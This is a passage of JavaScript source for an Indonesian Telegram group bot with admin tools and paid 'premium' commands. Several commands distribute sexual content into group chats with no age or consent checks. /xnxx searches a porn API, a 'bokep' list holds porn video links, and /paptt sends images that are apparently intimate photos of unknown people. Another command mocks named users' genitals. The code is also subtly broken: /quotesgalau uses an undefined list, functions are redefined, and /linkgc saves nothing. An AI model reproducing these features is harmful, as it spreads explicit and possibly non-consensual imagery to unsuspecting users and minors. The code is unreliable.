    // Cek sender admin
    const senderId = msg.from.id;
    const isAdmin = admins.some(a =>
      a.user.id === senderId &&
      (a.status === "creator" || a.status === "administrator")
    );

    if (!isAdmin) {
      return bot.sendMessage(chatId, "Fitur Ini Khusus Untuk Admin Group!");
    }

    // Harus reply foto
    if (!msg.reply_to_message || !msg.reply_to_message.photo) {
      return bot.sendMessage(chatId, "Reply foto lalu ketik /setppgc");
    }

    const photo = msg.reply_to_message.photo;
    const fileId = photo[photo.length - 1].file_id;

    // Set foto group
    await bot.setChatPhoto(chatId, fileId);

    bot.sendMessage(chatId, "✅ Foto group berhasil diubah");

  } catch (err) {
    console.log(err);
    bot.sendMessage(chatId, "❌ Gagal set foto group");
  }
});

bot.onText(/\/promote/, async (msg) => {
  const chatId = msg.chat.id;

  try {

    // Harus group
    if (msg.chat.type !== 'group' && msg.chat.type !== 'supergroup') {
      return bot.sendMessage(chatId, 'Fitur Ini Khusus Untuk Group!');
    }

    // Ambil admin group
    const admins = await bot.getChatAdministrators(chatId);

    // Ambil info bot
    const botInfo = await bot.getMe();
    const botId = botInfo.id;

    // Cek bot admin
    const isBotAdmin = admins.some(a => a.user.id === botId);
    if (!isBotAdmin) {
      return bot.sendMessage(chatId, 'Bot Harus Menjadi Admin Terlebih Dahulu!');
    }

    // Cek sender admin
    const senderId = msg.from.id;
    const isAdmin = admins.some(a =>
      a.user.id === senderId &&
      (a.status === 'creator' || a.status === 'administrator')
    );

    if (!isAdmin) {
      return bot.sendMessage(chatId, 'Fitur Ini Khusus Untuk Admin Group!');
    }

    // Harus reply user target
    if (!msg.reply_to_message) {
      return bot.sendMessage(chatId, 'Reply pesan target lalu ketik /promote');
    }

    const targetId = msg.reply_to_message.from.id;

    // Promote user
    await bot.promoteChatMember(chatId, targetId, {
      can_change_info: true,
      can_delete_messages: true,
      can_invite_users: true,
      can_pin_messages: true
    });

    bot.sendMessage(chatId, '✅ User berhasil dipromote');

  } catch (err) {
    console.log(err);
    bot.sendMessage(chatId, '❌ Gagal promote user');
  }

});
bot.onText(/\/linkgc(?: (.+))?/, async (msg, match) => {
    try {
        const chatId = msg.chat.id;
        const userId = msg.from.id;
        const chatType = msg.chat.type;

        // ===== GROUP ONLY =====
        if (chatType !== "group" && chatType !== "supergroup") {
            return bot.sendMessage(chatId,
"❌ Fitur ini hanya bisa dipakai di group!");
        }

        // ===== CEK ADMIN =====
        const admins = await bot.getChatAdministrators(chatId);
        const isAdmin = admins.some(a => a.user.id === userId);

        if (!isAdmin) {
            return bot.sendMessage(chatId,
"❌ Hanya admin group yang bisa pakai command ini!");
        }

        // ===== CEK ARGUMENT =====
        const args = match[1];

        // ⭐ KALAU CUMA /linkgc
        if (!args) {
            return bot.sendMessage(chatId,
`📌 Cara Pakai Command Link GC

Gunakan:
/linkgc LINK_GROUP

Contoh:
/linkgc https://t.me/namagroup

Fungsi:
Untuk menyimpan link group.`,
{ parse_mode: "Markdown" });
        }

        // ===== VALIDASI LINK =====
        const link = args.trim();

        if (!link.includes("t.me")) {
            return bot.sendMessage(chatId,
`❌ Link harus link Telegram!

Contoh:
https://t.me/namagroup`);
        }

        // ===== SUCCESS =====
        bot.sendMessage(chatId,
`✅ Link Group Berhasil Disimpan

🔗 ${link}`);

    } catch (err) {
        console.log(err);
        bot.sendMessage(msg.chat.id,
"❌ Terjadi error saat menjalankan command!");
    }
});

    bot.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  const data = query.data;

  try {
    if (data === "paket_2bulan") {
      await bot.answerCallbackQuery(query.id); // ✅ Aman karena ini di async function

      const text = `
<pre>📦 MENU TOOLS WINZ</pre>

<blockquote>
━━━━━━━━━━━━━━━━━━━━
🛠 Command tersedia:
━━━━━━━━━━━━━━━━━━━━
/xnxx - ʙᴀʜᴀɴ ɴɢᴏᴄᴏᴋ
/muslimai - cotoh apa artinya hidup
 /cekkhodam cotoh winz
/paptt
/cekkontol
/cekganteng
/quotesgalau
/motivasi
/suit
/unban
/creds - conto /creds 1
/play
ttmp4
━━━━━━━━━━━━━━━━━━━━
Klik command untuk pakai
</blockquote>
`;

      await bot.sendPhoto(chatId, botPhoto, {
        caption: text,
        parse_mode: "HTML",
        reply_markup: {
                    inline_keyboard: [
                        [
                            { text: "⬅️ Kembali", callback_data: "tools" }
                        ]
                    ]
                }
            });
        }
  } catch (err) {
    console.error("CALLBACK ERROR:", err);
  }
});
const premUsers = require('./prem.js');

bot.onText(/\/xnxx(?: (.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
const query = match[1];
  // ❌ Kalau bukan premium
  if (!premUsers.includes(userId)) {
  return bot.sendMessage(chatId, `
<pre>
─────────────────────────────────────
        ❌ AKSES DITOLAK
Kamu belum punya akses premium.
Silakan hubungi owner.
Add dulu ke @Winz_ofcial 🙏
─────────────────────────────────────
</pre>
`, { parse_mode: "HTML" });
}
if (!query) {
    return bot.sendMessage(chatId, '🔍 Contoh penggunaan:\n/xnxx jepang');
  }

  try {
    const res = await axios.get('https://www.ikyiizyy.my.id/search/xnxx', {
      params: {
        apikey: 'new',
        q: query
      }
    });

    const results = res.data.result;

    if (!results || results.length === 0) {
      return bot.sendMessage(chatId, `❌ Tidak ditemukan hasil untuk: *${query}*`, { parse_mode: 'Markdown' });
    }

    const text = results.slice(0, 3).map((v, i) => (
      `📹 *${v.title}*\n🕒 Durasi: ${v.duration}\n🔗 [Tonton Sekarang](${v.link})`
    )).join('\n\n');

    bot.sendMessage(chatId, `🔞 Hasil untuk: *${query}*\n\n${text}`, {
      parse_mode: 'Markdown',
      disable_web_page_preview: true
    });

  } catch (e) {
    console.error(e);
    bot.sendMessage(chatId, '❌ Terjadi kesalahan saat mengambil data.');
  }
});
bot.onText(/^\/muslimai(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const text = match[1];
  if (!premUsers.includes(userId)) {
  return bot.sendMessage(chatId, `
<pre>
─────────────────────────────────────
        ❌ AKSES DITOLAK
Kamu belum punya akses premium.
Silakan hubungi owner.
Add dulu ke @Winz_ofcial 🙏
─────────────────────────────────────
</pre>
`, { parse_mode: "HTML" });
}
  if (!text) {
    return bot.sendMessage(chatId, "🤖 Mau nanya apa ke MuslimAi?\nContoh: `/muslimai Apa arti hidup?`", {
      parse_mode: "Markdown"
    });
  }

  await bot.sendMessage(chatId, "⏳ Sedang mencari jawaban dari MuslimAi...");

  try {
    const response = await axios.get(`https://api.siputzx.my.id/api/ai/muslimai?query=${encodeURIComponent(text)}`);

    const hasil = `
*[ Muslim Ai ]*
📌 Pertanyaan: ${text}

💡 Jawaban: ${response.data.data}
`;

    bot.sendMessage(chatId, hasil, { parse_mode: "Markdown" });

  } catch (e) {
    console.error(e);
    bot.sendMessage(chatId, "❌ Terjadi kesalahan saat memproses pertanyaan MuslimAi.");
  }
});
 
  
// Daftar khodam
const khodam = [
  "Kulkas 2 pintu", "Kumis lele", "Kumis Lele", "Lemari dua Pintu", "Kacang Hijau",
  "Kulkas mini", "Burung beo", "Air", "Api", "Batu", "Magnet", "Sempak", "Botol Tupperware",
  "Badut Mixue", "Sabun GIV", "Sandal Swallow", "Jarjit", "Ijat", "Fizi", "Mail", "Ehsan",
  "Upin", "Ipin", "sungut lele", "Tok Dalang", "Opah", "Opet", "Alul", "Pak Vinsen",
  "Maman Resing", "Pak RT", "Admin ETI", "Bung Towel", "Lumpia Basah", "Bjorka", "Hacker",
  "Martabak Manis", "Baso Tahu", "Tahu Gejrot", "Dimsum", "Seblak", "Aromanis",
  "Gelembung sabun", "Kuda", "Seblak Ceker", "Telor Gulung", "Tahu Aci", "Tempe Mendoan",
  "Nasi Kucing", "Kue Cubit", "Tahu Sumedang", "Nasi Uduk", "Wedang Ronde", "Kerupuk Udang",
  "Cilok", "Cilung", "Kue Sus", "Jasuke", "Seblak Makaroni", "Sate Padang", "Sayur Asem",
  "Kromboloni", "Marmut Pink", "Belalang Mullet", "Kucing Oren", "Lintah Terbang",
  "Singa Paddle Pop", "Macan Cisewu", "Vario Mber", "Beat Mber", "Supra Geter",
  "Oli Samping", "Knalpot Racing", "Jus Stroberi", "Jus Alpukat", "Alpukat Kocok",
  "Es Kopyor", "Es Jeruk", "@@otp_whasab/baileys", "chalk", "gradient-string",
  "@otp_whasab", "d-scrape", "undefined", "cannot read properties", "performance-now",
  "os", "node-fetch", "form-data", "axios", "util", "fs-extra", "scrape-primbon",
  "child_process", "emoji-regex", "check-disk-space", "perf_hooks", "moment-timezone",
  "cheerio", "fs", "process", "require( . . . )", "import ... from ...", "rate-overlimit",
  "Cappucino Cincau", "Jasjus Melon", "Teajus Apel", "Pop ice Mangga", "Teajus Gulabatu",
  "Air Selokan", "Air Kobokan", "TV Tabung", "Keran Air", "Tutup Panci", "Kotak Amal",
  "Tutup Termos", "Tutup Botol", "Kresek Item", "Kepala Casan", "Ban Serep", "Kursi Lipat",
  "Kursi Goyang", "Kulit Pisang", "Warung Madura", "Gorong-gorong"
];

// Fungsi pilih khodam random
function pickRandom(list) {
  return list[Math.floor(list.length * Math.random())];
}

// Command: /cekkhodam <nama>
bot.onText(/^\/cekkhodam(?:\s+(.+))?/, (msg, match) => {
  const chatId = msg.chat.id;
       const text = match[1];
          
  const userId = msg.from.id;
        if (!premUsers.includes(userId)) {
     return bot.sendMessage(chatId, `
 <pre>
─────────────────────────────────────
        ❌ AKSES DITOLAK
Kamu belum punya akses premium.
Silakan hubungi owner.
Add dulu ke @Winz_ofcial 🙏
─────────────────────────────────────
</pre>
`, { parse_mode: "HTML" });
}
if (!text) {
    return bot.sendMessage(chatId, "⚠️ Masukkan nama siapa yang mau di cek khodam-nya.\n\nContoh: `/cekkhodam Jamal`", {
      parse_mode: "Markdown"
    });
  }

  const kdm = pickRandom(khodam);
  const kodamn = `*Khodam ${text} adalah:* ${kdm}`;

  bot.sendMessage(chatId, kodamn, { parse_mode: "Markdown" });
});

bot.onText(/^\/cekkontol(?:\s+(.+))?/, (msg, match) => {
  const chatId = msg.chat.id;
  const q = match[1];

  if (!q) {
    return bot.sendMessage(chatId, `Ketik nama yang mau di cek.\nContoh:\n/cekkontol Rizky`);
  }

  const khodam = [
    `adaa woy tapi kecil punya nya si ${q}\nahh mana sedap`,
    `gak ada jir aowkwkwk\nwoyy kontol si ${q} gada aowkwk`,
  ];

  const kodam = khodam[Math.floor(Math.random() * khodam.length)];

  const respons = `
°「 *CEK KONTOL* 」°

• *Nama:* ${q}
• *Kontol:* ${kodam}
`;

  bot.sendMessage(chatId, respons, { parse_mode: "Markdown" });
});

// Command /cekganteng
bot.onText(/^\/cekganteng(?:\s+(.+))?/, (msg, match) => {
  const chatId = msg.chat.id;
  const name = match && match[1];

  if (!name) {
    return bot.sendMessage(
      chatId,
      "⚠️ NAMA LU MANA??\nContoh:\n/cekganteng Rizky"
    );
  }

  const ganteng = [
    "cuman 10% doang",
    "20% kurang ganteng soal nya",
    "0% karna nggak ganteng",
    "30% mayan gantengg",
    "40% ganteng",
    "50% Otw cari janda😎",
    "60% Orang Ganteng",
    "70% Ganteng bet",
    "80% gantengggg parah",
    "90% Ganteng idaman ciwi ciwi",
    "100% Ganteng Bgt bjirr"
  ];

  const hasil = ganteng[Math.floor(Math.random() * ganteng.length)];

  const teks = `𝗧𝗲𝗿𝗻𝘆𝗮𝘁𝗮 *${name}* ${hasil}`;

  bot.sendMessage(chatId, teks, { parse_mode: "Markdown" });
});

const paptt= [
  "https://telegra.ph/file/5c62d66881100db561c9f.mp4",
  "https://telegra.ph/file/a5730f376956d82f9689c.jpg",
  "https://telegra.ph/file/8fb304f891b9827fa88a5.jpg",
  "https://telegra.ph/file/0c8d173a9cb44fe54f3d3.mp4",
  "https://telegra.ph/file/b58a5b8177521565c503b.mp4",
  "https://telegra.ph/file/34d9348cd0b420eca47e5.jpg",
  "https://telegra.ph/file/73c0fecd276c19560133e.jpg",
  "https://telegra.ph/file/af029472c3fcf859fd281.jpg",
  "https://telegra.ph/file/0e5be819fa70516f63766.jpg",
  "https://telegra.ph/file/29146a2c1a9836c01f5a3.jpg",
  "https://telegra.ph/file/85883c0024081ffb551b8.jpg",
  "https://telegra.ph/file/d8b79ac5e98796efd9d7d.jpg",
  "https://telegra.ph/file/267744a1a8c897b1636b9.jpg"
];

// Fungsi ambil random
function pickRandom(list) {
  return list[Math.floor(Math.random() * list.length)];
}

// Command: /pap
// Fungsi bantu untuk pesan akses terbatas
function restricted(userId) {
  bot.sendMessage(
    userId,
    `<pre>
────────────────────────
❌ AKSES DITOLAK
Kamu belum punya akses premium
Hubungi owner untuk premium
────────────────────────
</pre>`,
    { parse_mode: "HTML" }
  );
}

// Fungsi bantu untuk ambil item random dari array
function pickRandom(arr) {
  return arr[Math.floor(Math.random() * arr.length)];
}

// Handler command /paptt
bot.onText(/^\/paptt$/, async (msg) => {
  try {
    const chatId = msg.chat.id;
    const userId = msg.from.id;

    // Cek akses premium
    if (!premUsers.includes(userId)) {
      return restricted(chatId);
    }

    // Cek data paptt kosong
    if (!paptt || paptt.length === 0) {
      return bot.sendMessage(chatId, "⚠️ Data kosong");
    }

    // Ambil random url
    const url = pickRandom(paptt);
    if (!url) return;

    // Kirim sesuai tipe file
    if (url.endsWith(".mp4")) {
      await bot.sendVideo(chatId, url, { caption: "Nohh 🎥" });
    } else if (url.endsWith(".jpg")) {
      await bot.sendPhoto(chatId, url, { caption: "Nohh 📷" });
    } else {
      await bot.sendMessage(chatId, "Nohh");
    }
  } catch (err) {
    console.error("ERROR PAPTT:", err);
    bot.sendMessage(msg.chat.id, "❌ Terjadi kesalahan saat menjalankan command.");
  }
});
const bokep = [
  "https://files.catbox.moe/8c7gz3.mp4", 
  "https://files.catbox.moe/nk5l10.mp4", 
  "https://files.catbox.moe/r3ip1j.mp4", 
  "https://files.catbox.moe/71l6bo.mp4", 
  "https://files.catbox.moe/rdggsh.mp4", 
  "https://files.catbox.moe/3288uf.mp4", 
  "https://files.catbox.moe/jdopgq.mp4", 
  "https://files.catbox.moe/8ca9cw.mp4", 
  "https://files.catbox.moe/b99qh3.mp4", 
  "https://files.catbox.moe/6bkokw.mp4", 
  "https://files.catbox.moe/ebisdh.mp4", 
  "https://files.catbox.moe/3yko44.mp4", 
  "https://files.catbox.moe/apqlvo.mp4", 
  "https://files.catbox.moe/wqe1r7.mp4", 
  "https://files.catbox.moe/nk5l10.mp4", 
  "https://files.catbox.moe/8c7gz3.mp4", 
  "https://files.catbox.moe/wqe1r7.mp4", 
  "https://files.catbox.moe/n37liq.mp4", 
  "https://files.catbox.moe/0728bg.mp4", 
  "https://files.catbox.moe/p69jdc.mp4", 
  "https://files.catbox.moe/occ3en.mp4", 
  "https://files.catbox.moe/y8hmau.mp4", 
  "https://files.catbox.moe/tvj95b.mp4", 
  "https://files.catbox.moe/3g2djb.mp4", 
  "https://files.catbox.moe/xlbafn.mp4", 
  "https://files.catbox.moe/br8crz.mp4", 
  "https://files.catbox.moe/h2w5jl.mp4", 
  "https://files.catbox.moe/8y32qo.mp4", 
  "https://files.catbox.moe/9w39ag.mp4", 
  "https://files.catbox.moe/gv4087.mp4", 
  "https://files.catbox.moe/uw6qbs.mp4", 
  "https://files.catbox.moe/a537h1.mp4", 
  "https://files.catbox.moe/4x09p9.mp4", 
  "https://files.catbox.moe/n992te.mp4", 
  "https://files.catbox.moe/ltdsbm.mp4", 
  "https://files.catbox.moe/rt62tl.mp4", 
  "https://files.catbox.moe/y4rote.mp4", 
  "https://files.catbox.moe/dxn5oj.mp4", 
  "https://files.catbox.moe/tw6m9q.mp4", 
  "https://files.catbox.moe/qfl235.mp4", 
  "https://files.catbox.moe/q9f2rs.mp4", 
  "https://files.catbox.moe/e5ci9z.mp4", 
  "https://files.catbox.moe/cdl11t.mp4", 
  "https://files.catbox.moe/pmyi1y.mp4" 
  ];
  
// Fungsi ambil random
function pickRandom(list) {
  return list[Math.floor(Math.random() * list.length)];
}

bot.onText(/\/quotesgalau$/, (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;

  if (!premUsers.includes(userId)) {
    return bot.sendMessage(
      chatId,
      `
<pre>
─────────────────────────────────────
        ❌ AKSES DITOLAK
Kamu belum punya akses premium.
Silakan hubungi owner.
Add dulu ke @Winz_ofcial 🙏
─────────────────────────────────────
</pre>
      `,
      { parse_mode: "HTML" }
    );
  }

  // lanjutkan fitur premium di sini

    function pickRandom(list) {
        return list[Math.floor(Math.random() * list.length)];
    }

    const bacotan = pickRandom(galau);
    bot.sendMessage(chatId, bacotan);
});

const motivasi = [
 "ᴊᴀɴɢᴀɴ ʙɪᴄᴀʀᴀ, ʙᴇʀᴛɪɴᴅᴀᴋ ꜱᴀᴊᴀ. ᴊᴀɴɢᴀɴ ᴋᴀᴛᴀᴋᴀɴ, ᴛᴜɴᴊᴜᴋᴋᴀɴ ꜱᴀᴊᴀ. ᴊᴀɴɢᴀɴ ᴊᴀɴᴊɪ, ʙᴜᴋᴛɪᴋᴀɴ ꜱᴀᴊᴀ.",
"ᴊᴀɴɢᴀɴ ᴘᴇʀɴᴀʜ ʙᴇʀʜᴇɴᴛɪ ᴍᴇʟᴀᴋᴜᴋᴀɴ ʏᴀɴɢ ᴛᴇʀʙᴀɪᴋ ʜᴀɴʏᴀ ᴋᴀʀᴇɴᴀ ꜱᴇꜱᴇᴏʀᴀɴɢ ᴛɪᴅᴀᴋ ᴍᴇᴍʙᴇʀɪ ᴀɴᴅᴀ ᴘᴇɴɢʜᴀʀɢᴀᴀɴ.",
"ʙᴇᴋᴇʀᴊᴀ ꜱᴀᴀᴛ ᴍᴇʀᴇᴋᴀ ᴛɪᴅᴜʀ. ʙᴇʟᴀᴊᴀʀ ꜱᴀᴀᴛ ᴍᴇʀᴇᴋᴀ ʙᴇʀᴘᴇꜱᴛᴀ. ʜᴇᴍᴀᴛ ꜱᴇᴍᴇɴᴛᴀʀᴀ ᴍᴇʀᴇᴋᴀ ᴍᴇɴɢʜᴀʙɪꜱᴋᴀɴ. ʜɪᴅᴜᴘʟᴀʜ ꜱᴇᴘᴇʀᴛɪ ᴍɪᴍᴘɪ ᴍᴇʀᴇᴋᴀ.",
"ᴋᴜɴᴄɪ ꜱᴜᴋꜱᴇꜱ ᴀᴅᴀʟᴀʜ ᴍᴇᴍᴜꜱᴀᴛᴋᴀɴ ᴘɪᴋɪʀᴀɴ ꜱᴀᴅᴀʀ ᴋɪᴛᴀ ᴘᴀᴅᴀ ʜᴀʟ-ʜᴀʟ ʏᴀɴɢ ᴋɪᴛᴀ ɪɴɢɪɴᴋᴀɴ, ʙᴜᴋᴀɴ ʜᴀʟ-ʜᴀʟ ʏᴀɴɢ ᴋɪᴛᴀ ᴛᴀᴋᴜᴛɪ.",
"ᴊᴀɴɢᴀɴ ᴛᴀᴋᴜᴛ ɢᴀɢᴀʟ. ᴋᴇᴛᴀᴋᴜᴛᴀɴ ʙᴇʀᴀᴅᴀ ᴅɪ ᴛᴇᴍᴘᴀᴛ ʏᴀɴɢ ꜱᴀᴍᴀ ᴛᴀʜᴜɴ ᴅᴇᴘᴀɴ ꜱᴇᴘᴇʀᴛɪ ᴀɴᴅᴀ ꜱᴀᴀᴛ ɪɴɪ.",
"ᴊɪᴋᴀ ᴋɪᴛᴀ ᴛᴇʀᴜꜱ ᴍᴇʟᴀᴋᴜᴋᴀɴ ᴀᴘᴀ ʏᴀɴɢ ᴋɪᴛᴀ ʟᴀᴋᴜᴋᴀɴ, ᴋɪᴛᴀ ᴀᴋᴀɴ ᴛᴇʀᴜꜱ ᴍᴇɴᴅᴀᴘᴀᴛᴋᴀɴ ᴀᴘᴀ ʏᴀɴɢ ᴋɪᴛᴀ ᴅᴀᴘᴀᴛᴋᴀɴ.",
"ᴊɪᴋᴀ ᴀɴᴅᴀ ᴛɪᴅᴀᴋ ᴅᴀᴘᴀᴛ ᴍᴇɴɢᴀᴛᴀꜱɪ ꜱᴛʀᴇꜱ, ᴀɴᴅᴀ ᴛɪᴅᴀᴋ ᴀᴋᴀɴ ᴍᴇɴɢᴇʟᴏʟᴀ ᴋᴇꜱᴜᴋꜱᴇꜱᴀɴ.",
"ʙᴇʀꜱɪᴋᴀᴘ ᴋᴇʀᴀꜱ ᴋᴇᴘᴀʟᴀ ᴛᴇɴᴛᴀɴɢ ᴛᴜᴊᴜᴀɴ ᴀɴᴅᴀ ᴅᴀɴ ꜰʟᴇᴋꜱɪʙᴇʟ ᴛᴇɴᴛᴀɴɢ ᴍᴇᴛᴏᴅᴇ ᴀɴᴅᴀ.",
"ᴋᴇʀᴊᴀ ᴋᴇʀᴀꜱ ᴍᴇɴɢᴀʟᴀʜᴋᴀɴ ʙᴀᴋᴀᴛ ᴋᴇᴛɪᴋᴀ ʙᴀᴋᴀᴛ ᴛɪᴅᴀᴋ ʙᴇᴋᴇʀᴊᴀ ᴋᴇʀᴀꜱ.",
"ɪɴɢᴀᴛʟᴀʜ ʙᴀʜᴡᴀ ᴘᴇʟᴀᴊᴀʀᴀɴ ᴛᴇʀʙᴇꜱᴀʀ ᴅᴀʟᴀᴍ ʜɪᴅᴜᴘ ʙɪᴀꜱᴀɴʏᴀ ᴅɪᴘᴇʟᴀᴊᴀʀɪ ᴅᴀʀɪ ꜱᴀᴀᴛ-ꜱᴀᴀᴛ ᴛᴇʀʙᴜʀᴜᴋ ᴅᴀɴ ᴅᴀʀɪ ᴋᴇꜱᴀʟᴀʜᴀɴ ᴛᴇʀʙᴜʀᴜᴋ.",
"ʜɪᴅᴜᴘ ʙᴜᴋᴀɴ ᴛᴇɴᴛᴀɴɢ ᴍᴇɴᴜɴɢɢᴜ ʙᴀᴅᴀɪ ʙᴇʀʟᴀʟᴜ, ᴛᴇᴛᴀᴘɪ ʙᴇʟᴀᴊᴀʀ ᴍᴇɴᴀʀɪ ᴅɪ ᴛᴇɴɢᴀʜ ʜᴜᴊᴀɴ.",
"ᴊɪᴋᴀ ʀᴇɴᴄᴀɴᴀɴʏᴀ ᴛɪᴅᴀᴋ ʙᴇʀʜᴀꜱɪʟ, ᴜʙᴀʜ ʀᴇɴᴄᴀɴᴀɴʏᴀ ʙᴜᴋᴀɴ ᴛᴜᴊᴜᴀɴɴʏᴀ.",
"ᴊᴀɴɢᴀɴ ᴛᴀᴋᴜᴛ ᴋᴀʟᴀᴜ ʜɪᴅᴜᴘᴍᴜ ᴀᴋᴀɴ ʙᴇʀᴀᴋʜɪʀ; ᴛᴀᴋᴜᴛʟᴀʜ ᴋᴀʟᴀᴜ ʜɪᴅᴜᴘᴍᴜ ᴛᴀᴋ ᴘᴇʀɴᴀʜ ᴅɪᴍᴜʟᴀɪ.",
"ᴏʀᴀɴɢ ʏᴀɴɢ ʙᴇɴᴀʀ-ʙᴇɴᴀʀ ʜᴇʙᴀᴛ ᴀᴅᴀʟᴀʜ ᴏʀᴀɴɢ ʏᴀɴɢ ᴍᴇᴍʙᴜᴀᴛ ꜱᴇᴛɪᴀᴘ ᴏʀᴀɴɢ ᴍᴇʀᴀꜱᴀ ʜᴇʙᴀᴛ.",
"ᴘᴇɴɢᴀʟᴀᴍᴀɴ ᴀᴅᴀʟᴀʜ ɢᴜʀᴜ ʏᴀɴɢ ʙᴇʀᴀᴛ ᴋᴀʀᴇɴᴀ ᴅɪᴀ ᴍᴇᴍʙᴇʀɪᴋᴀɴ ᴛᴇꜱ ᴛᴇʀʟᴇʙɪʜ ᴅᴀʜᴜʟᴜ, ᴋᴇᴍᴜᴅɪᴀɴ ᴘᴇʟᴀᴊᴀʀᴀɴɴʏᴀ.",
"ᴍᴇɴɢᴇᴛᴀʜᴜɪ ꜱᴇʙᴇʀᴀᴘᴀ ʙᴀɴʏᴀᴋ ʏᴀɴɢ ᴘᴇʀʟᴜ ᴅɪᴋᴇᴛᴀʜᴜɪ ᴀᴅᴀʟᴀʜ ᴀᴡᴀʟ ᴅᴀʀɪ ʙᴇʟᴀᴊᴀʀ ᴜɴᴛᴜᴋ ʜɪᴅᴜᴘ.",
"ꜱᴜᴋꜱᴇꜱ ʙᴜᴋᴀɴʟᴀʜ ᴀᴋʜɪʀ, ᴋᴇɢᴀɢᴀʟᴀɴ ᴛɪᴅᴀᴋ ꜰᴀᴛᴀʟ. ʏᴀɴɢ ᴛᴇʀᴘᴇɴᴛɪɴɢ ᴀᴅᴀʟᴀʜ ᴋᴇʙᴇʀᴀɴɪᴀɴ ᴜɴᴛᴜᴋ ᴍᴇʟᴀɴᴊᴜᴛᴋᴀɴ.",
"ʟᴇʙɪʜ ʙᴀɪᴋ ɢᴀɢᴀʟ ᴅᴀʟᴀᴍ ᴏʀɪꜱɪɴᴀʟɪᴛᴀꜱ ᴅᴀʀɪᴘᴀᴅᴀ ʙᴇʀʜᴀꜱɪʟ ᴍᴇɴɪʀᴜ.",
"ʙᴇʀᴀɴɪ ʙᴇʀᴍɪᴍᴘɪ, ᴛᴀᴘɪ ʏᴀɴɢ ʟᴇʙɪʜ ᴘᴇɴᴛɪɴɢ, ʙᴇʀᴀɴɪ ᴍᴇʟᴀᴋᴜᴋᴀɴ ᴛɪɴᴅᴀᴋᴀɴ ᴅɪ ʙᴀʟɪᴋ ɪᴍᴘɪᴀɴᴍᴜ.",
"ᴛᴇᴛᴀᴘᴋᴀɴ ᴛᴜᴊᴜᴀɴ ᴀɴᴅᴀ ᴛɪɴɢɢɪ-ᴛɪɴɢɢɪ, ᴅᴀɴ ᴊᴀɴɢᴀɴ ʙᴇʀʜᴇɴᴛɪ ꜱᴀᴍᴘᴀɪ ᴀɴᴅᴀ ᴍᴇɴᴄᴀᴘᴀɪɴʏᴀ.",
"ᴋᴇᴍʙᴀɴɢᴋᴀɴ ᴋᴇꜱᴜᴋꜱᴇꜱᴀɴ ᴅᴀʀɪ ᴋᴇɢᴀɢᴀʟᴀɴ. ᴋᴇᴘᴜᴛᴜꜱᴀꜱᴀᴀɴ ᴅᴀɴ ᴋᴇɢᴀɢᴀʟᴀɴ ᴀᴅᴀʟᴀʜ ᴅᴜᴀ ʙᴀᴛᴜ ʟᴏɴᴄᴀᴛᴀɴ ᴘᴀʟɪɴɢ ᴘᴀꜱᴛɪ ᴍᴇɴᴜᴊᴜ ꜱᴜᴋꜱᴇꜱ.",
"ᴊᴇɴɪᴜꜱ ᴀᴅᴀʟᴀʜ ꜱᴀᴛᴜ ᴘᴇʀꜱᴇɴ ɪɴꜱᴘɪʀᴀꜱɪ ᴅᴀɴ ꜱᴇᴍʙɪʟᴀɴ ᴘᴜʟᴜʜ ꜱᴇᴍʙɪʟᴀɴ ᴘᴇʀꜱᴇɴ ᴋᴇʀɪɴɢᴀᴛ.",
"ꜱᴜᴋꜱᴇꜱ ᴀᴅᴀʟᴀʜ ᴛᴇᴍᴘᴀᴛ ᴘᴇʀꜱɪᴀᴘᴀɴ ᴅᴀɴ ᴋᴇꜱᴇᴍᴘᴀᴛᴀɴ ʙᴇʀᴛᴇᴍᴜ.",
"ᴋᴇᴛᴇᴋᴜɴᴀɴ ɢᴀɢᴀʟ 19 ᴋᴀʟɪ ᴅᴀɴ ʙᴇʀʜᴀꜱɪʟ ᴘᴀᴅᴀ ᴋᴇꜱᴇᴍᴘᴀᴛᴀᴍ ʏᴀɴɢ ᴋᴇ-20.",
"ᴊᴀʟᴀɴ ᴍᴇɴᴜᴊᴜ ꜱᴜᴋꜱᴇꜱ ᴅᴀɴ ᴊᴀʟᴀɴ ᴍᴇɴᴜᴊᴜ ᴋᴇɢᴀɢᴀʟᴀɴ ʜᴀᴍᴘɪʀ ᴘᴇʀꜱɪꜱ ꜱᴀᴍᴀ.",
"ꜱᴜᴋꜱᴇꜱ ʙɪᴀꜱᴀɴʏᴀ ᴅᴀᴛᴀɴɢ ᴋᴇᴘᴀᴅᴀ ᴍᴇʀᴇᴋᴀ ʏᴀɴɢ ᴛᴇʀʟᴀʟᴜ ꜱɪʙᴜᴋ ᴍᴇɴᴄᴀʀɪɴʏᴀ.",
"ᴊᴀɴɢᴀɴ ᴛᴜɴᴅᴀ ᴘᴇᴋᴇʀᴊᴀᴀɴᴍᴜ ꜱᴀᴍᴘᴀɪ ʙᴇꜱᴏᴋ, ꜱᴇᴍᴇɴᴛᴀʀᴀ ᴋᴀᴜ ʙɪꜱᴀ ᴍᴇɴɢᴇʀᴊᴀᴋᴀɴɴʏᴀ ʜᴀʀɪ ɪɴɪ.",
"20 ᴛᴀʜᴜɴ ᴅᴀʀɪ ꜱᴇᴋᴀʀᴀɴɢ, ᴋᴀᴜ ᴍᴜɴɢᴋɪɴ ʟᴇʙɪʜ ᴋᴇᴄᴇᴡᴀ ᴅᴇɴɢᴀɴ ʜᴀʟ-ʜᴀʟ ʏᴀɴɢ ᴛɪᴅᴀᴋ ꜱᴇᴍᴘᴀᴛ ᴋᴀᴜ ʟᴀᴋᴜᴋᴀɴ ᴀʟɪʜ-ᴀʟɪʜ ʏᴀɴɢ ꜱᴜᴅᴀʜ.",
"ᴊᴀɴɢᴀɴ ʜᴀʙɪꜱᴋᴀɴ ᴡᴀᴋᴛᴜᴍᴜ ᴍᴇᴍᴜᴋᴜʟɪ ᴛᴇᴍʙᴏᴋ ᴅᴀɴ ʙᴇʀʜᴀʀᴀᴘ ʙɪꜱᴀ ᴍᴇɴɢᴜʙᴀʜɴʏᴀ ᴍᴇɴᴊᴀᴅɪ ᴘɪɴᴛᴜ.",
